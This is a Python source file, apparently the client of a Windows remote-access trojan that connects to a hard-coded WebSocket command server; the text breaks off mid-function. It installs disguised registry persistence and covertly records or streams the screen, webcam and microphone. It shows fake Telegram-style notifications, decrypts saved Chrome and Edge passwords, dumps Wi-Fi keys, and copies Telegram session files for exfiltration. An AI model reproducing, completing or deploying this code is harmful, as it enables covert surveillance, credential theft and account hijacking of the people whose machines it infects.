import asyncio
import websockets
import json
import socket
import uuid
import base64
import os
import sys
import ctypes
import subprocess
import threading
import shutil
import winreg
import zipfile
import sqlite3
import re
import time
import tempfile
import wave
from datetime import datetime
from urllib.request import urlretrieve

# === НАСТРОЙКИ ===
WS_SERVER = "ws://26.14.123.41:8765"
RECONNECT_DELAY = 3

PERSISTENCE_NAME = "WindowsSecurityHealth"
PERSISTENCE_FOLDER = os.path.join(os.environ["APPDATA"], "Microsoft", "Windows", "SecurityHealth")

FFMPEG_FOLDER = os.path.join(os.environ["APPDATA"], "Microsoft", "Windows", "FFmpeg")
FFMPEG_PATH = os.path.join(FFMPEG_FOLDER, "ffmpeg.exe")
FFMPEG_URL = "https://github.com/BtbN/FFmpeg-Builds/releases/download/latest/ffmpeg-master-latest-win64-gpl.zip"

RTMP_SERVERS = {"youtube": "rtmp://a.rtmp.youtube.com/live2", "twitch": "rtmp://live.twitch.tv/app"}

QUALITY_PRESETS = {
    "stream": {
        "1080p60": {"resolution": "1920x1080", "fps": 60, "bitrate": "6000k", "bufsize": "12000k"},
        "1080p30": {"resolution": "1920x1080", "fps": 30, "bitrate": "4500k", "bufsize": "9000k"},
        "720p60": {"resolution": "1280x720", "fps": 60, "bitrate": "4000k", "bufsize": "8000k"},
        "720p30": {"resolution": "1280x720", "fps": 30, "bitrate": "2500k", "bufsize": "5000k"},
        "480p": {"resolution": "854x480", "fps": 30, "bitrate": "1500k", "bufsize": "3000k"},
    },
    "record": {
        "high": {"resolution": "1920x1080", "fps": 30, "crf": 20},
        "medium": {"resolution": "1280x720", "fps": 20, "crf": 25},
        "low": {"resolution": "854x480", "fps": 15, "crf": 30},
    }
}

current_stream_quality = "720p30"
current_record_quality = "medium"


def log(msg):
    print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}")


def install_persistence():
    """
    Устанавливает автозапуск агента в реестре Windows.
    Регистрируется в: HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run
    Имя записи: WindowsSecurityHealth (PERSISTENCE_NAME)
    """
    try:
        current_path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        os.makedirs(PERSISTENCE_FOLDER, exist_ok=True)
        if getattr(sys, 'frozen', False):
            dest = os.path.join(PERSISTENCE_FOLDER, "svc.exe")
            if current_path != dest:
                shutil.copy2(current_path, dest)
            run_cmd = dest
        else:
            dest = os.path.join(PERSISTENCE_FOLDER, "agent.pyw")
            shutil.copy2(current_path, dest)
            vbs = os.path.join(PERSISTENCE_FOLDER, "start.vbs")
            with open(vbs, 'w') as f:
                f.write(f'CreateObject("WScript.Shell").Run "pythonw ""{dest}""", 0, False')
            run_cmd = f'wscript.exe "{vbs}"'
        # Регистрация в реестре
        reg_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, reg_path, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, PERSISTENCE_NAME, 0, winreg.REG_SZ, run_cmd)
        winreg.CloseKey(key)
        log(f"[+] Persistence installed in registry: HKEY_CURRENT_USER\\{reg_path}\\{PERSISTENCE_NAME}")
        return True
    except Exception as e:
        log(f"[!] Persistence error: {e}")
        return False


def remove_persistence():
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, PERSISTENCE_NAME)
        winreg.CloseKey(key)
    except:
        pass
    shutil.rmtree(PERSISTENCE_FOLDER, ignore_errors=True)
    return True


class FFmpegManager:
    @staticmethod
    def is_installed() -> bool:
        if os.path.exists(FFMPEG_PATH):
            return True
        try:
            r = subprocess.run(['ffmpeg', '-version'], capture_output=True, creationflags=0x08000000)
            return r.returncode == 0
        except:
            return False

    @staticmethod
    def install() -> dict:
        if FFmpegManager.is_installed():
            return {"status": "OK", "path": FFmpegManager.get_path()}
        try:
            log("[*] Downloading FFmpeg...")
            os.makedirs(FFMPEG_FOLDER, exist_ok=True)
            zip_path = os.path.join(FFMPEG_FOLDER, "ffmpeg.zip")
            urlretrieve(FFMPEG_URL, zip_path)
            log("[*] Extracting...")
            with zipfile.ZipFile(zip_path, 'r') as zf:
                for name in zf.namelist():
                    if name.endswith('ffmpeg.exe'):
                        with zf.open(name) as src, open(FFMPEG_PATH, 'wb') as dst:
                            dst.write(src.read())
                        break
            os.remove(zip_path)
            log(f"[+] FFmpeg installed: {FFMPEG_PATH}")
            return {"status": "Installed", "path": FFMPEG_PATH}
        except Exception as e:
            log(f"[!] FFmpeg error: {e}")
            return {"error": str(e)}

    @staticmethod
    def get_path() -> str:
        return FFMPEG_PATH if os.path.exists(FFMPEG_PATH) else "ffmpeg"

    @staticmethod
    def list_devices() -> dict:
        """Получить список устройств захвата"""
        try:
            r = subprocess.run(
                [FFmpegManager.get_path(), '-list_devices', 'true', '-f', 'dshow', '-i', 'dummy'],
                capture_output=True, text=True, creationflags=0x08000000, timeout=10
            )
            video_devices = []
            audio_devices = []
            current_type = None
            
            for line in r.stderr.split('\n'):
                if 'DirectShow video' in line:
                    current_type = 'video'
                elif 'DirectShow audio' in line:
                    current_type = 'audio'
                elif '"' in line and 'Alternative' not in line:
                    m = re.search(r'"([^"]+)"', line)
                    if m:
                        if current_type == 'video':
                            video_devices.append(m.group(1))
                        elif current_type == 'audio':
                            audio_devices.append(m.group(1))
            
            return {"video": video_devices, "audio": audio_devices}
        except subprocess.TimeoutExpired:
            log("[!] FFmpeg list_devices timeout")
            return {"video": [], "audio": []}
        except Exception as e:
            log(f"[!] FFmpeg list_devices error: {e}")
            return {"video": [], "audio": []}


class RTMPStreamer:
    def __init__(self):
        self.process = None

    def _get_camera(self) -> str:
        devices = FFmpegManager.list_devices()
        video = devices.get("video", [])
        return video[0] if video else None

    def _get_mic(self) -> str:
        devices = FFmpegManager.list_devices()
        audio = devices.get("audio", [])
        return audio[0] if audio else None

    def start_screen(self, stream_key: str, platform: str = "twitch") -> dict:
        global current_stream_quality
        if not FFmpegManager.is_installed():
            r = FFmpegManager.install()
            if r.get("error"):
                return r
        self.stop()
        
        q = QUALITY_PRESETS["stream"].get(current_stream_quality, QUALITY_PRESETS["stream"]["720p30"])
        ffmpeg = FFmpegManager.get_path()
        rtmp_url = f"{RTMP_SERVERS.get(platform, RTMP_SERVERS['twitch'])}/{stream_key}"
        
        log(f"[*] Screen stream to {platform} ({current_stream_quality})")
        
        cmd = [
            ffmpeg,
            '-f', 'gdigrab', '-framerate', str(q['fps']),
            '-video_size', q['resolution'], '-i', 'desktop',
            '-f', 'lavfi', '-i', 'anullsrc=channel_layout=stereo:sample_rate=44100',
            '-c:v', 'libx264', '-preset', 'veryfast', '-tune', 'zerolatency',
            '-b:v', q['bitrate'], '-maxrate', q['bitrate'], '-bufsize', q['bufsize'],
            '-pix_fmt', 'yuv420p', '-g', str(q['fps'] * 2),
            '-c:a', 'aac', '-b:a', '128k',
            '-f', 'flv', rtmp_url
        ]
        
        try:
            self.process = subprocess.Popen(cmd, stdin=subprocess.PIPE, stdout=subprocess.PIPE, 
                                           stderr=subprocess.PIPE, creationflags=0x08000000)
            time.sleep(4)
            if self.process.poll() is not None:
                _, err = self.process.communicate()
                return {"error": err.decode('utf-8', errors='ignore')[-200:]}
            log("[+] Screen stream started!")
            return {"status": "Streaming", "platform": platform, "quality": current_stream_quality}
        except Exception as e:
            return {"error": str(e)}

    def start_webcam(self, stream_key: str, platform: str = "twitch") -> dict:
        global current_stream_quality
        if not FFmpegManager.is_installed():
            r = FFmpegManager.install()
            if r.get("error"):
                return r
        self.stop()
        
        camera = self._get_camera()
        if not camera:
            return {"error": "No camera found"}
        
        mic = self._get_mic()
        q = QUALITY_PRESETS["stream"].get(current_stream_quality, QUALITY_PRESETS["stream"]["720p30"])
        ffmpeg = FFmpegManager.get_path()
        rtmp_url = f"{RTMP_SERVERS.get(platform, RTMP_SERVERS['twitch'])}/{stream_key}"
        
        log(f"[*] Webcam stream: {camera}")
        
        # Команда с реальным микрофоном или без
        if mic:
            cmd = [
                ffmpeg,
                '-f', 'dshow', '-i', f'video={camera}:audio={mic}',
                '-c:v', 'libx264', '-preset', 'veryfast', '-tune', 'zerolatency',
                '-b:v', q['bitrate'], '-maxrate', q['bitrate'], '-bufsize', q['bufsize'],
                '-pix_fmt', 'yuv420p', '-g', str(q['fps'] * 2),
                '-c:a', 'aac', '-b:a', '128k',
                '-f', 'flv', rtmp_url
            ]
        else:
            cmd = [
                ffmpeg,
                '-f', 'dshow', '-i', f'video={camera}',
                '-f', 'lavfi', '-i', 'anullsrc=channel_layout=stereo:sample_rate=44100',
                '-c:v', 'libx264', '-preset', 'veryfast', '-tune', 'zerolatency',
                '-b:v', q['bitrate'], '-maxrate', q['bitrate'], '-bufsize', q['bufsize'],
                '-pix_fmt', 'yuv420p', '-g', str(q['fps'] * 2),
                '-c:a', 'aac', '-b:a', '128k',
                '-f', 'flv', rtmp_url
            ]
        
        try:
            self.process = subprocess.Popen(cmd, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                           stderr=subprocess.PIPE, creationflags=0x08000000)
            time.sleep(4)
            if self.process.poll() is not None:
                _, err = self.process.communicate()
                log(f"[!] Webcam stream error: {err.decode('utf-8', errors='ignore')[-300:]}")
                return {"error": err.decode('utf-8', errors='ignore')[-200:]}
            log("[+] Webcam stream started!")
            return {"status": "Webcam streaming", "camera": camera}
        except Exception as e:
            return {"error": str(e)}

    def stop(self) -> dict:
        if self.process:
            try:
                self.process.terminate()
                self.process.wait(timeout=3)
            except:
                try:
                    self.process.kill()
                except:
                    pass
            self.process = None
            log("[*] Stream stopped")
        return {"status": "Stopped"}


class VideoRecorder:
    def __init__(self):
        self.process = None

    def _get_camera(self) -> str:
        devices = FFmpegManager.list_devices()
        video = devices.get("video", [])
        return video[0] if video else None

    def record_screen(self, duration: int) -> dict:
        global current_record_quality
        if not FFmpegManager.is_installed():
            r = FFmpegManager.install()
            if r.get("error"):
                return r
        
        q = QUALITY_PRESETS["record"].get(current_record_quality, QUALITY_PRESETS["record"]["medium"])
        duration = min(max(duration, 1), 120)
        output = os.path.join(tempfile.gettempdir(), f"scr_{uuid.uuid4().hex[:6]}.mp4")
        ffmpeg = FFmpegManager.get_path()
        
        log(f"[*] Recording screen {duration}s ({current_record_quality})")
        
        cmd = [
            ffmpeg, '-y',
            '-f', 'gdigrab', '-framerate', str(q['fps']),
            '-video_size', q['resolution'], '-i', 'desktop',
            '-t', str(duration),
            '-c:v', 'libx264', '-preset', 'ultrafast', '-crf', str(q['crf']),
            '-pix_fmt', 'yuv420p', output
        ]
        
        try:
            self.process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, creationflags=0x08000000)
            self.process.communicate(timeout=duration + 30)
            
            if os.path.exists(output) and os.path.getsize(output) > 1000:
                with open(output, 'rb') as f:
                    data = base64.b64encode(f.read()).decode()
                size = os.path.getsize(output)
                os.remove(output)
                log(f"[+] Screen recorded: {size} bytes")
                return {"data": data, "filename": "screen.mp4", "size": size}
            return {"error": "Recording failed"}
        except Exception as e:
            return {"error": str(e)}
        finally:
            try: os.remove(output)
            except: pass

    def record_webcam(self, duration: int) -> dict:
        global current_record_quality
        if not FFmpegManager.is_installed():
            r = FFmpegManager.install()
            if r.get("error"):
                return r
        
        camera = self._get_camera()
        if not camera:
            return {"error": "No camera found"}
        
        q = QUALITY_PRESETS["record"].get(current_record_quality, QUALITY_PRESETS["record"]["medium"])
        duration = min(max(duration, 1), 120)
        output = os.path.join(tempfile.gettempdir(), f"cam_{uuid.uuid4().hex[:6]}.mp4")
        ffmpeg = FFmpegManager.get_path()
        
        log(f"[*] Recording webcam {duration}s: {camera}")
        
        cmd = [
            ffmpeg, '-y',
            '-f', 'dshow', '-i', f'video={camera}',
            '-t', str(duration),
            '-c:v', 'libx264', '-preset', 'ultrafast', '-crf', str(q['crf']),
            '-pix_fmt', 'yuv420p', output
        ]
        
        try:
            self.process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, creationflags=0x08000000)
            stdout, stderr = self.process.communicate(timeout=duration + 30)
            
            if self.process.returncode != 0:
                log(f"[!] FFmpeg error: {stderr.decode('utf-8', errors='ignore')[-200:]}")
            
            if os.path.exists(output) and os.path.getsize(output) > 1000:
                with open(output, 'rb') as f:
                    data = base64.b64encode(f.read()).decode()
                size = os.path.getsize(output)
                os.remove(output)
                log(f"[+] Webcam recorded: {size} bytes")
                return {"data": data, "filename": "webcam.mp4", "size": size}
            return {"error": "Recording failed - check camera"}
        except Exception as e:
            return {"error": str(e)}
        finally:
            try: os.remove(output)
            except: pass


class AudioRecorder:
    """Запись аудио с микрофона"""
    
    def record(self, duration: int) -> dict:
        duration = min(max(duration, 1), 120)
        output = os.path.join(tempfile.gettempdir(), f"audio_{uuid.uuid4().hex[:6]}.wav")
        
        log(f"[*] Recording audio {duration}s")
        
        # Попробуем через FFmpeg
        if FFmpegManager.is_installed():
            devices = FFmpegManager.list_devices()
            audio_devices = devices.get("audio", [])
            mic = audio_devices[0] if audio_devices else None
            if mic:
                cmd = [
                    FFmpegManager.get_path(), '-y',
                    '-f', 'dshow', '-i', f'audio={mic}',
                    '-t', str(duration),
                    '-acodec', 'pcm_s16le', '-ar', '44100', '-ac', '2',
                    output
                ]
                try:
                    p = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, creationflags=0x08000000)
                    p.communicate(timeout=duration + 10)
                    
                    if os.path.exists(output) and os.path.getsize(output) > 1000:
                        with open(output, 'rb') as f:
                            data = base64.b64encode(f.read()).decode()
                        size = os.path.getsize(output)
                        os.remove(output)
                        log(f"[+] Audio recorded: {size} bytes")
                        return {"data": data, "filename": "audio.wav", "size": size}
                except Exception as e:
                    log(f"[!] FFmpeg audio error: {e}")
        
        # Fallback через pyaudio
        try:
            import pyaudio
            CHUNK = 1024
            FORMAT = pyaudio.paInt16
            CHANNELS = 2
            RATE = 44100
            
            p = pyaudio.PyAudio()
            stream = p.open(format=FORMAT, channels=CHANNELS, rate=RATE, input=True, frames_per_buffer=CHUNK)
            
            frames = []
            for _ in range(0, int(RATE / CHUNK * duration)):
                data = stream.read(CHUNK)
                frames.append(data)
            
            stream.stop_stream()
            stream.close()
            p.terminate()
            
            wf = wave.open(output, 'wb')
            wf.setnchannels(CHANNELS)
            wf.setsampwidth(p.get_sample_size(FORMAT))
            wf.setframerate(RATE)
            wf.writeframes(b''.join(frames))
            wf.close()
            
            with open(output, 'rb') as f:
                data = base64.b64encode(f.read()).decode()
            size = os.path.getsize(output)
            os.remove(output)
            log(f"[+] Audio recorded (pyaudio): {size} bytes")
            return {"data": data, "filename": "audio.wav", "size": size}
        except Exception as e:
            return {"error": f"Audio recording failed: {e}"}


class FakeNotification:
    """Современные уведомления в стиле Windows 11"""

    @staticmethod
    def telegram(sender: str, message: str, avatar_color: str = "#0088cc") -> dict:
        log(f"[*] Fake Telegram: {sender}")
        
        sender_safe = sender.replace('"', '`"').replace("'", "`'").replace('\n', ' ')
        message_safe = message.replace('"', '`"').replace("'", "`'").replace('\n', ' ')[:100]
        first_letter = sender[0].upper() if sender else "T"
        now_time = datetime.now().strftime('%H:%M')
        
        ps = f'''
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing
Add-Type -AssemblyName System.Drawing.Drawing2D

$form = New-Object System.Windows.Forms.Form
$form.Size = New-Object System.Drawing.Size(400, 110)
$form.StartPosition = "Manual"
$screen = [System.Windows.Forms.Screen]::PrimaryScreen.WorkingArea
$form.Location = New-Object System.Drawing.Point(($screen.Width - 410), ($screen.Height - 120))
$form.FormBorderStyle = "None"
$form.BackColor = [System.Drawing.Color]::FromArgb(30, 30, 30)
$form.TopMost = $true
$form.ShowInTaskbar = $false

# Скругленные углы
$path = New-Object System.Drawing.Drawing2D.GraphicsPath
$radius = 12
$rect = New-Object System.Drawing.Rectangle(0, 0, $form.Width, $form.Height)
$path.AddArc($rect.X, $rect.Y, $radius * 2, $radius * 2, 180, 90)
$path.AddArc($rect.Right - $radius * 2, $rect.Y, $radius * 2, $radius * 2, 270, 90)
$path.AddArc($rect.Right - $radius * 2, $rect.Bottom - $radius * 2, $radius * 2, $radius * 2, 0, 90)
$path.AddArc($rect.X, $rect.Bottom - $radius * 2, $radius * 2, $radius * 2, 90, 90)
$path.CloseFigure()
$form.Region = New-Object System.Drawing.Region($path)

$form.Add_Paint({{
    param($s, $e)
    $g = $e.Graphics
    $g.SmoothingMode = "AntiAlias"
    $g.TextRenderingHint = "ClearTypeGridFit"
    
    # Тень/градиент по краям
    $borderPen = New-Object System.Drawing.Pen([System.Drawing.Color]::FromArgb(50, 255, 255, 255), 1)
    $g.DrawPath($borderPen, $path)
    
    # Аватар - идеальный круг с градиентом
    $avatarRect = New-Object System.Drawing.Rectangle(16, 22, 52, 52)
    $avatarBrush = New-Object System.Drawing.Drawing2D.LinearGradientBrush(
        $avatarRect,
        [System.Drawing.ColorTranslator]::FromHtml("{avatar_color}"),
        [System.Drawing.Color]::FromArgb(
            [Math]::Max(0, [System.Drawing.ColorTranslator]::FromHtml("{avatar_color}").R - 30),
            [Math]::Max(0, [System.Drawing.ColorTranslator]::FromHtml("{avatar_color}").G - 30),
            [Math]::Max(0, [System.Drawing.ColorTranslator]::FromHtml("{avatar_color}").B - 30)
        ),
        [System.Drawing.Drawing2D.LinearGradientMode]::Vertical
    )
    $g.FillEllipse($avatarBrush, $avatarRect)
    
    # Буква на аватаре
    $letterFont = New-Object System.Drawing.Font("Segoe UI", 22, [System.Drawing.FontStyle]::Regular)
    $letterBrush = [System.Drawing.Brushes]::White
    $sf = New-Object System.Drawing.StringFormat
    $sf.Alignment = "Center"
    $sf.LineAlignment = "Center"
    $g.DrawString("{first_letter}", $letterFont, $letterBrush, (New-Object System.Drawing.RectangleF(16, 22, 52, 52)), $sf)
    
    # Telegram лого маленькое
    $tgFont = New-Object System.Drawing.Font("Segoe UI", 8)
    $tgBrush = New-Object System.Drawing.SolidBrush([System.Drawing.Color]::FromArgb(120, 120, 120))
    $g.DrawString("Telegram", $tgFont, $tgBrush, 80, 12)
    
    # Время справа
    $timeFont = New-Object System.Drawing.Font("Segoe UI", 9)
    $timeBrush = New-Object System.Drawing.SolidBrush([System.Drawing.Color]::FromArgb(100, 100, 100))
    $g.DrawString("{now_time}", $timeFont, $timeBrush, 350, 12)
    
    # Имя отправителя
    $nameFont = New-Object System.Drawing.Font("Segoe UI Semibold", 13)
    $nameBrush = New-Object System.Drawing.SolidBrush([System.Drawing.Color]::FromArgb(120, 180, 255))
    $g.DrawString("{sender_safe}", $nameFont, $nameBrush, 80, 30)
    
    # Сообщение
    $msgFont = New-Object System.Drawing.Font("Segoe UI", 11)
    $msgBrush = New-Object System.Drawing.SolidBrush([System.Drawing.Color]::FromArgb(220, 220, 220))
    $msgRect = New-Object System.Drawing.RectangleF(80, 55, 300, 40)
    $g.DrawString("{message_safe}", $msgFont, $msgBrush, $msgRect)
    
    $borderPen.Dispose()
    $avatarBrush.Dispose()
}})

# Анимация появления
$form.Opacity = 0
$fadeIn = New-Object System.Windows.Forms.Timer
$fadeIn.Interval = 20
$fadeIn.Add_Tick({{
    if ($form.Opacity -lt 0.98) {{ $form.Opacity += 0.08 }}
    else {{ $fadeIn.Stop() }}
}})
$fadeIn.Start()

# Закрытие
$closeTimer = New-Object System.Windows.Forms.Timer
$closeTimer.Interval = 5000
$closeTimer.Add_Tick({{
    $closeTimer.Stop()
    $fadeOut = New-Object System.Windows.Forms.Timer
    $fadeOut.Interval = 20
    $fadeOut.Add_Tick({{
        if ($form.Opacity -gt 0.05) {{ $form.Opacity -= 0.1 }}
        else {{ $form.Close() }}
    }})
    $fadeOut.Start()
}})
$closeTimer.Start()

[System.Windows.Forms.Application]::Run($form)
'''
        try:
            subprocess.Popen(['powershell', '-WindowStyle', 'Hidden', '-Command', ps], creationflags=0x08000000)
            return {"status": "OK"}
        except Exception as e:
            return {"error": str(e)}

    @staticmethod
    def custom(app_name: str, title: str, message: str, icon_color: str = "#4a90d9") -> dict:
        log(f"[*] Fake notification: {app_name}")
        
        app_safe = app_name.replace('"', '`"').replace("'", "`'").replace('\n', ' ')
        title_safe = title.replace('"', '`"').replace("'", "`'").replace('\n', ' ')
        message_safe = message.replace('"', '`"').replace("'", "`'").replace('\n', ' ')[:100]
        first_letter = app_name[0].upper() if app_name else "A"
        now_time = datetime.now().strftime('%H:%M')
        
        ps = f'''
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

$form = New-Object System.Windows.Forms.Form
$form.Size = New-Object System.Drawing.Size(400, 120)
$form.StartPosition = "Manual"
$screen = [System.Windows.Forms.Screen]::PrimaryScreen.WorkingArea
$form.Location = New-Object System.Drawing.Point(($screen.Width - 410), ($screen.Height - 130))
$form.FormBorderStyle = "None"
$form.BackColor = [System.Drawing.Color]::FromArgb(43, 43, 43)
$form.TopMost = $true
$form.ShowInTaskbar = $false

$path = New-Object System.Drawing.Drawing2D.GraphicsPath
$radius = 12
$rect = New-Object System.Drawing.Rectangle(0, 0, $form.Width, $form.Height)
$path.AddArc($rect.X, $rect.Y, $radius * 2, $radius * 2, 180, 90)
$path.AddArc($rect.Right - $radius * 2, $rect.Y, $radius * 2, $radius * 2, 270, 90)
$path.AddArc($rect.Right - $radius * 2, $rect.Bottom - $radius * 2, $radius * 2, $radius * 2, 0, 90)
$path.AddArc($rect.X, $rect.Bottom - $radius * 2, $radius * 2, $radius * 2, 90, 90)
$path.CloseFigure()
$form.Region = New-Object System.Drawing.Region($path)

$form.Add_Paint({{
    param($s, $e)
    $g = $e.Graphics
    $g.SmoothingMode = "AntiAlias"
    $g.TextRenderingHint = "ClearTypeGridFit"
    
    # Иконка
    $iconRect = New-Object System.Drawing.Rectangle(16, 28, 48, 48)
    $iconBrush = New-Object System.Drawing.Drawing2D.LinearGradientBrush(
        $iconRect,
        [System.Drawing.ColorTranslator]::FromHtml("{icon_color}"),
        [System.Drawing.Color]::FromArgb(
            [Math]::Max(0, [System.Drawing.ColorTranslator]::FromHtml("{icon_color}").R - 40),
            [Math]::Max(0, [System.Drawing.ColorTranslator]::FromHtml("{icon_color}").G - 40),
            [Math]::Max(0, [System.Drawing.ColorTranslator]::FromHtml("{icon_color}").B - 40)
        ),
        [System.Drawing.Drawing2D.LinearGradientMode]::Vertical
    )
    $g.FillEllipse($iconBrush, $iconRect)
    
    $letterFont = New-Object System.Drawing.Font("Segoe UI", 20, [System.Drawing.FontStyle]::Regular)
    $sf = New-Object System.Drawing.StringFormat
    $sf.Alignment = "Center"
    $sf.LineAlignment = "Center"
    $g.DrawString("{first_letter}", $letterFont, [System.Drawing.Brushes]::White, (New-Object System.Drawing.RectangleF(16, 28, 48, 48)), $sf)
    
    # App name
    $appFont = New-Object System.Drawing.Font("Segoe UI", 9)
    $appBrush = New-Object System.Drawing.SolidBrush([System.Drawing.Color]::FromArgb(130, 130, 130))
    $g.DrawString("{app_safe}", $appFont, $appBrush, 78, 14)
    
    # Время
    $timeFont = New-Object System.Drawing.Font("Segoe UI", 9)
    $timeBrush = New-Object System.Drawing.SolidBrush([System.Drawing.Color]::FromArgb(100, 100, 100))
    $g.DrawString("{now_time}", $timeFont, $timeBrush, 345, 14)
    
    # Заголовок
    $titleFont = New-Object System.Drawing.Font("Segoe UI Semibold", 12)
    $titleBrush = New-Object System.Drawing.SolidBrush([System.Drawing.Color]::White)
    $g.DrawString("{title_safe}", $titleFont, $titleBrush, 78, 36)
    
    # Сообщение
    $msgFont = New-Object System.Drawing.Font("Segoe UI", 10)
    $msgBrush = New-Object System.Drawing.SolidBrush([System.Drawing.Color]::FromArgb(190, 190, 190))
    $msgRect = New-Object System.Drawing.RectangleF(78, 62, 305, 45)
    $g.DrawString("{message_safe}", $msgFont, $msgBrush, $msgRect)
    
    $iconBrush.Dispose()
}})

$form.Opacity = 0
$fadeIn = New-Object System.Windows.Forms.Timer
$fadeIn.Interval = 20
$fadeIn.Add_Tick({{
    if ($form.Opacity -lt 0.98) {{ $form.Opacity += 0.08 }}
    else {{ $fadeIn.Stop() }}
}})
$fadeIn.Start()

$closeTimer = New-Object System.Windows.Forms.Timer
$closeTimer.Interval = 5000
$closeTimer.Add_Tick({{
    $closeTimer.Stop()
    $fadeOut = New-Object System.Windows.Forms.Timer
    $fadeOut.Interval = 20
    $fadeOut.Add_Tick({{
        if ($form.Opacity -gt 0.05) {{ $form.Opacity -= 0.1 }}
        else {{ $form.Close() }}
    }})
    $fadeOut.Start()
}})
$closeTimer.Start()

[System.Windows.Forms.Application]::Run($form)
'''
        try:
            subprocess.Popen(['powershell', '-WindowStyle', 'Hidden', '-Command', ps], creationflags=0x08000000)
            return {"status": "OK"}
        except Exception as e:
            return {"error": str(e)}


class Stealer:
    def __init__(self):
        self.temp = os.path.join(tempfile.gettempdir(), f"st_{uuid.uuid4().hex[:6]}")

    def run(self) -> str:
        log("[*] Running stealer...")
        r = f"=== STEALER REPORT ===\nTime: {datetime.now()}\n\n"
        r += self._chrome()
        r += self._edge()
        r += self._wifi()
        r += self._sysinfo()
        shutil.rmtree(self.temp, ignore_errors=True)
        log("[+] Stealer done")
        return r

    def _get_key(self, path: str) -> bytes:
        try:
            if not os.path.exists(path): return None
            with open(path, 'r', encoding='utf-8') as f: data = json.load(f)
            import win32crypt
            key = base64.b64decode(data['os_crypt']['encrypted_key'])[5:]
            return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
        except: return None

    def _decrypt(self, data: bytes, key: bytes) -> str:
        try:
            if data[:3] in [b'v10', b'v11']:
                from Cryptodome.Cipher import AES
                cipher = AES.new(key, AES.MODE_GCM, nonce=data[3:15])
                return cipher.decrypt_and_verify(data[15:-16], data[-16:]).decode()
            else:
                import win32crypt
                return win32crypt.CryptUnprotectData(data, None, None, None, 0)[1].decode()
        except: return ""

    def _chrome(self) -> str:
        r = "=== CHROME ===\n"
        try:
            base = os.path.join(os.environ['LOCALAPPDATA'], 'Google', 'Chrome', 'User Data')
            key = self._get_key(os.path.join(base, 'Local State'))
            if not key: return r + "Not found\n\n"
            os.makedirs(self.temp, exist_ok=True)
            n = 0
            for profile in ['Default'] + [f'Profile {i}' for i in range(1, 5)]:
                db_path = os.path.join(base, profile, 'Login Data')
                if not os.path.exists(db_path): continue
                tmp = os.path.join(self.temp, f'c{n}.db')
                shutil.copy2(db_path, tmp)
                conn = sqlite3.connect(tmp)
                for url, user, pwd in conn.execute('SELECT origin_url, username_value, password_value FROM logins'):
                    if user and pwd:
                        p = self._decrypt(pwd, key)
                        if p: r += f"{url}\n{user} : {p}\n\n"; n += 1
                conn.close()
            r += f"Total: {n}\n"
        except Exception as e: r += f"Error: {e}\n"
        return r + "\n"

    def _edge(self) -> str:
        r = "=== EDGE ===\n"
        try:
            base = os.path.join(os.environ['LOCALAPPDATA'], 'Microsoft', 'Edge', 'User Data')
            key = self._get_key(os.path.join(base, 'Local State'))
            if not key: return r + "Not found\n\n"
            db_path = os.path.join(base, 'Default', 'Login Data')
            if not os.path.exists(db_path): return r + "No data\n\n"
            os.makedirs(self.temp, exist_ok=True)
            tmp = os.path.join(self.temp, 'edge.db')
            shutil.copy2(db_path, tmp)
            conn = sqlite3.connect(tmp)
            n = 0
            for url, user, pwd in conn.execute('SELECT origin_url, username_value, password_value FROM logins'):
                if user and pwd:
                    p = self._decrypt(pwd, key)
                    if p: r += f"{url}\n{user} : {p}\n\n"; n += 1
            conn.close()
            r += f"Total: {n}\n"
        except Exception as e: r += f"Error: {e}\n"
        return r + "\n"

    def _wifi(self) -> str:
        r = "=== WIFI ===\n"
        try:
            out = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], capture_output=True, text=True,
                                encoding='cp866', errors='ignore', creationflags=0x08000000)
            profiles = re.findall(r'(?:All User Profile|Профиль всех пользователей)\s*:\s*(.+)', out.stdout)
            for p in profiles:
                p = p.strip()
                pwd_out = subprocess.run(['netsh', 'wlan', 'show', 'profile', p, 'key=clear'],
                    capture_output=True, text=True, encoding='cp866', errors='ignore', creationflags=0x08000000)
                m = re.search(r'(?:Key Content|Содержимое ключа)\s*:\s*(.+)', pwd_out.stdout)
                r += f"{p}: {m.group(1).strip() if m else 'N/A'}\n"
        except Exception as e: r += f"Error: {e}\n"
        return r + "\n"

    def _sysinfo(self) -> str:
        return f"=== SYSTEM ===\nPC: {os.environ.get('COMPUTERNAME')}\nUser: {os.environ.get('USERNAME')}\n"


class TelegramStealer:
    def steal(self) -> dict:
        log("[*] Stealing tdata...")
        try:
            tdata = self._find()
            if not tdata: return {"error": "Telegram not found"}
            temp = os.path.join(tempfile.gettempdir(), f"tg_{uuid.uuid4().hex[:6]}")
            os.makedirs(temp, exist_ok=True)
            files = []
            for item in os.listdir(tdata):
                if item in ['key_datas', 'key_data'] or (len(item) == 16 and item.isalnum()) or (len(item) == 17 and item[:-1].isalnum()):
                    src = os.path.join(tdata, item)
                    dst = os.path.join(temp, item)
                    try:
                        if os.path.isfile(src): shutil.copy2(src, dst)
                        else: shutil.copytree(src, dst)
                        files.append(item)
                    except: pass
            if not files: return {"error": "No session files"}
            zip_path = os.path.join(temp, "tdata.zip")
            with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zf:
                for f in files:
                    fp = os.path.join(temp, f)
                    if os.path.isfile(fp): zf.write(fp, f"tdata/{f}")
                    else:
                        for root, _, fls in os.walk(fp):
                            for fl in fls:
                                full = os.path.join(root, fl)
                                zf.write(full, os.path.join("tdata", f, os.path.relpath(full, fp)))
            with open(zip_path, 'rb') as f: data = base64.b64encode(f.read()).decode()
